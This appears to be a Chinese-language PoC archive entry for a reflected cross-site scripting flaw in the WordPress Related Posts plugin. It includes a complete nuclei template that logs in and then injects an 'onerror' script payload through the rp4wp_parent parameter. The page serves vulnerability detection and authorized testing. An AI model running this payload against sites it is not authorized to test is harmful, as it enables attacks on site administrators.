---
title: 'wp-related-post-xss: WordPress Related Posts <= 2.1.1 - Cross Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: never5
product: WordPress Related Posts
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-related-post-xss.yaml
biupoc_url: https://poc.biu.life/ti/EeayenpQ8UBq8h-DiNfryd0J7QwxFGmSS61bhS-NXiMIz1v3FSCymPIkVk_VqN7lcPbsrdsbXqvtq8uCaRzEr94CvYIwNcZNWuz36NGlLsGZGu-SO8-x2m7Sl-NJ
references:
- https://s4e.io/tools/wordpress-related-posts-cross-site-scripting
- https://www.relatedpostsforwp.com/changelog/
- https://github.com/barrykooij/related-posts-for-wp
- https://wpscan.com/vulnerability/37e0a033-3dee-476d-ae86-68354e8f0b1c/
- https://patchstack.com/database/wordpress/plugin/custom-related-posts/vulnerability/wordpress-custom-related-posts-1-7-4-cross-site-scripting-xss-vulnerability
---

# wp-related-post-xss: WordPress Related Posts <= 2.1.1 - Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EeayenpQ8UBq8h-DiNfryd0J7QwxFGmSS61bhS-NXiMIz1v3FSCymPIkVk_VqN7lcPbsrdsbXqvtq8uCaRzEr94CvYIwNcZNWuz36NGlLsGZGu-SO8-x2m7Sl-NJ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Related Posts
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Related Posts plugin before 2.1.1 contains an Reflected XSS via rp4wp_parent

## PoC

```yaml
id: wp-related-post-xss

info:
  name: WordPress Related Posts <= 2.1.1 - Cross Site Scripting
  author: arafatansari
  severity: medium
  description: |
    WordPress Related Posts plugin before 2.1.1 contains an Reflected XSS via rp4wp_parent
  reference:
    - https://huntr.dev/bounties/7c9bd2d2-2a6f-420c-a45e-716600cf810e/
    - https://wordpress.org/plugins/wordpress-23-related-posts-plugin/advanced/
  metadata:
    verified: true
    max-request: 2
  tags: wp-plugin,xss,relatedposts,authenticated,huntr,wordpress,wp,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        log={{username}}&pwd={{password}}&wp-submit=Log+In
      - |
        GET /wp-admin/admin.php?page=rp4wp_link_related&rp4wp_parent=156x%27%22%3E%3Cimg+src%3Dx+onerror%3Dalert%28document.domain%29%3E HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<img src=x onerror=alert(document.domain)>&action=edit'
          - 'All Posts</a>'
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 490a00463044022063f6ae655108d5992e796ddaad90f57388cc29fd42b5eb6e6bebbb074f9a8e7e02200e544a3cb8cde401ec71773f58e1a281c301df2eadf4b968afcc90b3815ce1cd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-related-post-xss-wordpress-related-posts-2-1-1-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-related-post-xss-wordpress-related-posts-2-1-1-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-related-post-xss.yaml
- https://s4e.io/tools/wordpress-related-posts-cross-site-scripting
- https://www.relatedpostsforwp.com/changelog/
- https://github.com/barrykooij/related-posts-for-wp
- https://wpscan.com/vulnerability/37e0a033-3dee-476d-ae86-68354e8f0b1c/
- https://patchstack.com/database/wordpress/plugin/custom-related-posts/vulnerability/wordpress-custom-related-posts-1-7-4-cross-site-scripting-xss-vulnerability
